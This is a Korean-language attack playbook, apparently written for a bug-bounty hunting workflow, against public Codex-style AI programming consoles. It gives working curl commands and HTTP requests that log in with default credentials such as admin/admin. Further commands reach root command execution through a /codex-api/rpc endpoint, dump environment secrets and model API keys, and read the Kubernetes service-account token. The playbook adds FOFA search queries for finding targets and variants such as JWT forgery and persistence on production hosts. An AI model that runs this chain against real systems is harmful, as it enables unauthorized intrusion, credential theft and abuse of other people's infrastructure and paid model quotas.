# 클라우드 IDE / Codex 계열 AI 프로그래밍 플랫폼: 약한 비밀번호→Root RCE→자격 증명 체인

> 유형: 인증 결함 + 위험한 RPC + 컨테이너/클러스터 자격 증명 체인  
> 작성 여부는 오직 `vuln-report-format.md`만 따른다. 짧은 표 포인터는 제목으로 검색한다.

---

## Codex 계열 프로그래밍 콘솔 RPC(짧은 표에 포인터 있음)

인식: 공인 프로그래밍 콘솔에 `/tenant-api/login` + `/codex-api/rpc`가 있다(또는 동종 테넌트 로그인 + Codex RPC). 대화형 bash 도구가 아니며(그 공격은 `agent-tool-exec-test.md` 참조), VS Code의 로그인 장벽 없는 environ 읽기도 아니다(그 공격은 `path-traversal-lfi-test.md` 참조).

공격: 현재 사이트. 인증 없는 기본 엔드포인트로 세션을 얻은 뒤 `command/exec` / `fs/*` / `env`. Cookie 없이도 `meta/methods`를 시도한다. 인식되면 현재 사이트만 공격하고 새 FOFA 시드 개설은 금지한다.

성공 판정: root이고 hostname이 지속 컴퓨팅 플레인 Pod처럼 보이며, 클러스터 SA 또는 모델 Key를 읽어낼 수 있어야 한다.

가짜 포인트: 와일드카드 인증서 임시 인스턴스는 언제든 소멸; 로그인만 있고 RPC는 없음; 모델이 실행했다고 입으로만 말함. 반쪽 체인(로그인만)은 RPC를 계속 파고, 짧은 표에 뚫린 것으로 넣지 않는다.

---

## 1. 패턴 프로파일(보면 바로 테스트)

| 특징 | 예시 |
|------|------|
| 도메인/제품 | AI 코딩 어시스턴트, playbook, Codex 계열 콘솔(특정 업체로 고정하지 않음) |
| 경로 | `/tenant-api/login`, `/codex-api/rpc`, `/tenant-api/*` |
| 프레임워크 흔적 | OpenAI Codex, `@openai/codex`, thread/model RPC |
| 환경 | dev / pre / fat / gray / sandbox(**공인망에 노출된 DEV 우선 스캔**, 그다음 프로덕션 동형 찾기) |
| 기본 계정/비밀번호 | 이 형태 콘솔의 날것 기본 진입구(`admin/admin` 류), **사이트별 로그인 폼 사전이 아님** |

**한 줄 체인:**

```
약한 비밀번호/미인증 로그인 → 테넌트 세션(JWT/Cookie)
  → POST /codex-api/rpc method=command/exec（root）
  → env / fs에서 클러스터 SA + 모델 API Key + 초대 코드 읽기
  → 쿼터 소모 / 잠재적 횡적 이동 / 지속성
```

---

## 2. 최소 탐지 매트릭스(각 후보 Host)

### 2.1 지문

```bash
# 로그인 면
curl -sk -o /dev/null -w "%{http_code}" -X POST "https://HOST/tenant-api/login" \
  -H "Content-Type: application/json" -d '{"username":"x","password":"y"}'

# RPC 면(Cookie 없을 때도 오류 형태 확인: 401 vs method not found vs 직통)
curl -sk -X POST "https://HOST/codex-api/rpc" \
  -H "Content-Type: application/json" \
  -d '{"method":"meta/methods","params":{}}'
```

생존 신호:
- 로그인이 JSON(userId / session / 비밀번호 오류)을 반환하고 사이트 전체 405 HTML이 아님
- RPC가 JSON-RPC 형태 / methods 목록 / 미로그인 명확한 오류를 반환
- 프론트엔드 제목에 codex / playbook / 프로그래밍 콘솔 포함

### 2.2 약한 비밀번호(로그인)

**현재 사이트**의 이 형태 콘솔에서는 기본 자격 증명만 그대로 시도한다(`dig-scope` §4.1.1: 로그인 폼 사전 공격은 반드시 할 필요는 없음). 한눈에:

```bash
curl -sk -X POST "https://HOST/tenant-api/login" \
  -H "Content-Type: application/json" \
  -d '{"username":"admin","password":"admin"}' -D -
```

흔한 것: `admin/admin`, `admin/123456`; `TENANT_ADMIN_USERNAMES` / 초대 코드가 있으면 열쇠로도 쓴다. 진입점이 없거나 반증되면 멈추고, 인증 코드를 오래 붙잡지 않는다.

성공: `Set-Cookie: tenant_session=...` 또는 body에 `userId` + admin 신분 포함.

### 2.3 RCE / 파일 / 메타 메서드(로그인 후)

```bash
# 메서드 열거
curl -sk -X POST "https://HOST/codex-api/rpc" \
  -H "Content-Type: application/json" \
  -b "tenant_session=SESSION" \
  -d '{"method":"meta/methods","params":{}}'

# 명령 실행(최소 증명: id / whoami / hostname)
curl -sk -X POST "https://HOST/codex-api/rpc" \
  -H "Content-Type: application/json" \
  -b "tenant_session=SESSION" \
  -d '{"method":"command/exec","params":{"command":["id"]}}'

# 디렉터리 / 파일 읽기
-d '{"method":"fs/readDirectory","params":{"path":"/"}}'
-d '{"method":"fs/readFile","params":{"path":"/etc/os-release"}}'

# 환경 변수(비밀 키)
-d '{"method":"command/exec","params":{"command":["env"]}}'

# 클러스터 SA(컨테이너가 클러스터 내부에 있을 때)
-d '{"method":"command/exec","params":{"command":["cat","/var/run/secrets/kubernetes.io/serviceaccount/token"]}}'
```

**위험 메서드 목록(적중 시 고가치):**

| method | 의미 |
|--------|------|
| `command/exec` | 임의 명령 |
| `fs/readFile` / `fs/writeFile` / `fs/remove` / `fs/readDirectory` | 파일 시스템 |
| `meta/methods` | 능력 표면 열거 |
| `thread/start` / `model/list` | AI 세션 및 모델(Key 소모) |
| git 관련 RPC | 코드 저장소 읽기/쓰기 |

---

## 3. 피해 증명을 어떻게 써야 탄탄한가(SRC)

우선 증거 순서:

1. **Root RCE**: `id` → `uid=0(root)`(최소, 재검증 가능)
2. **환경 및 지속 서비스**: hostname이 컴퓨트 플레인 Pod 이름처럼 보임 ≠ 무작위 임시 샌드박스 문구
3. **키**: 모델 `*_API_KEY`(보고서에서 중간 구간 마스킹 가능)
4. **클러스터**: `KUBERNETES_SERVICE_HOST` + SA token 읽기 가능
5. **초대 코드 / 관리자 사용자 이름**: 지속 계정 등록 가능
6. **RPC 표면 너비**: 80+ methods에서 위험 목록 일부만 잘라내면 충분

**경계 명확히:**
- 공인망 비인가 / 약한 비밀번호만인지
- root 여부, 클러스터 내부 여부
- Key를 외부 모델 할당량 소모에 사용할 수 있는지
- DEV vs 프로덕션: DEV만 있으면 본문에 환경을 명시; **prod 동형**을 찾을 수 있다면 함께 공략하는 것이 더 안정적

**가짜 포인트를 다시 못 박는다:** 와일드카드 인증서 임시 인스턴스는 언제든 파괴됨 → 뚫린 것으로 치지 않는다. 지속적 컴퓨팅 면 + 자격 증명 체인이라야 다음에 기록한다. 반쪽(로그인만 있고 RPC 없음)은 계속 파고, 뚫린 것으로 표에 넣지 않는다.

---

## 4. 자산을 어떻게 찾는가

**현재 사이트만 공략한다.** `/tenant-api/login`, `/codex-api/rpc`를 인식하면 이 host에서 §2를 공략하고, 인식하자마자 새 시드를 열거나 FOFA 전 네트워크 동일 껍질을 여는 것은 금지(hunt-iter 시작; `dig-scope` 한 시드 폐쇄 루프). 우량 루트 도메인은 되먹임만 하고, 이 시드의 남은 활성 면을 다 파낸 뒤에야 검색한다.

아래 문장은 **이 작업의 이 시드가 이미 Codex / 프로그래밍 콘솔 이 라인**일 때만 이 시드 결과를 뒤지는 데 쓰고, 같은 프레임워크를 인식했다고 별도 공장을 여는 것이 아니다:

```
body="/codex-api/rpc" || body="/tenant-api/login"
body="codex-api" && body="tenant"
body="@openai/codex" || body="command/exec"
```

현재 사이트 JS 안의 `tenant-api`, `codex-api`, RPC method, 초대 코드는 이 사이트 목록과 맞추고, 새 시드를 여는 데 가져가지 않는다.

---

## 5. 동형 변형(admin/admin만 알지 말 것)

1. **무인증 RPC**: 쿠키 없이 바로 `command/exec` / `meta/methods`
2. **가입 인터페이스 + 고정 초대 코드**: env 또는 프런트엔드 하드코딩 `TENANT_INVITE_CODE`
3. **JWT 약한 키 / 알고리즘 none**: `tenant_session` 위조 admin
4. **WebSocket / 다른 게이트웨이**: 동일 출처 Codex가 WS로 명령 푸시
5. **동일 시드 sibling**: `-dev` 제거 / 프로덕션 host는 한눈 차분만 (새 path / 응답 코드가 바뀌어야 승격). 이를 위해 새 시드 FOFA를 여는 것은 금지
6. **멀티테넌트 격리**: 일반 사용자 session도 `command/exec` 가능한가 (수직 권한 상승 RCE)

---

## 6. 운용 규율

- 명령 실행은 **id / hostname / 지정 경로 읽기 전용 cat**만 수행; 파괴적 쓰기, 채굴, 내부망 스캔 브루트포스 금지
- 보고서에 키를 작성할 때 마스킹 정책에 유의 (플랫폼이 전체를 요구하면 전체 그대로, 아니면 중간 마스킹 + 길이 설명)
- 업로드/다운로드 가능한 데서 멈추지 말 것; 이 체인의 가치는 **RCE + 키 + 클러스터**
- 반쪽 체인(로그인만, RCE 없음)이면 RPC 계속 파기

---

## 7. 대조 골격(실사이트 없음)

| 항목 | 값 |
|----|-----|
| 로그인 | `POST /tenant-api/login` 인증 없는 기본 엔드포인트 → `tenant_session` |
| RCE | `POST /codex-api/rpc` `command/exec` → root |
| 환경 | 컴퓨팅 평면 Pod; 클러스터 API 내부망 |
| 체인 상 자산 | 모델 Key, SA token, 초대 코드, 광범위 RPC |
| 작성 여부 | `vuln-report-format.md`만 인정. DEV 수록 여부는 SRC 기준 확인; prod 동형이 있으면 더 안정적 |

재현 골격(HOST / SESSION은 현재 사이트 실제 값으로 교체):

```http
POST /tenant-api/login HTTP/1.1
Host: HOST
Content-Type: application/json

{"username":"admin","password":"admin"}
```

```http
POST /codex-api/rpc HTTP/1.1
Host: HOST
Content-Type: application/json
Cookie: tenant_session=SESSION

{"method":"command/exec","params":{"command":["id"]}}
```

---

## 8. 한 문장

**공인망 Codex 계열 프로그래밍 콘솔: 현재 사이트에서는 먼저 `/tenant-api/login`의 그대로 노출된 기본 엔드포인트와 등록 코드를 공략하고, 이어서 `/codex-api/rpc`의 `command/exec`+`fs/*`+`env`를 공략해 root+클러스터+API Key로 폐쇄 루프를 완성한다. 식별되면 현재 사이트만 공략하고, 프로덕션 면의 영속화를 우선한다.**
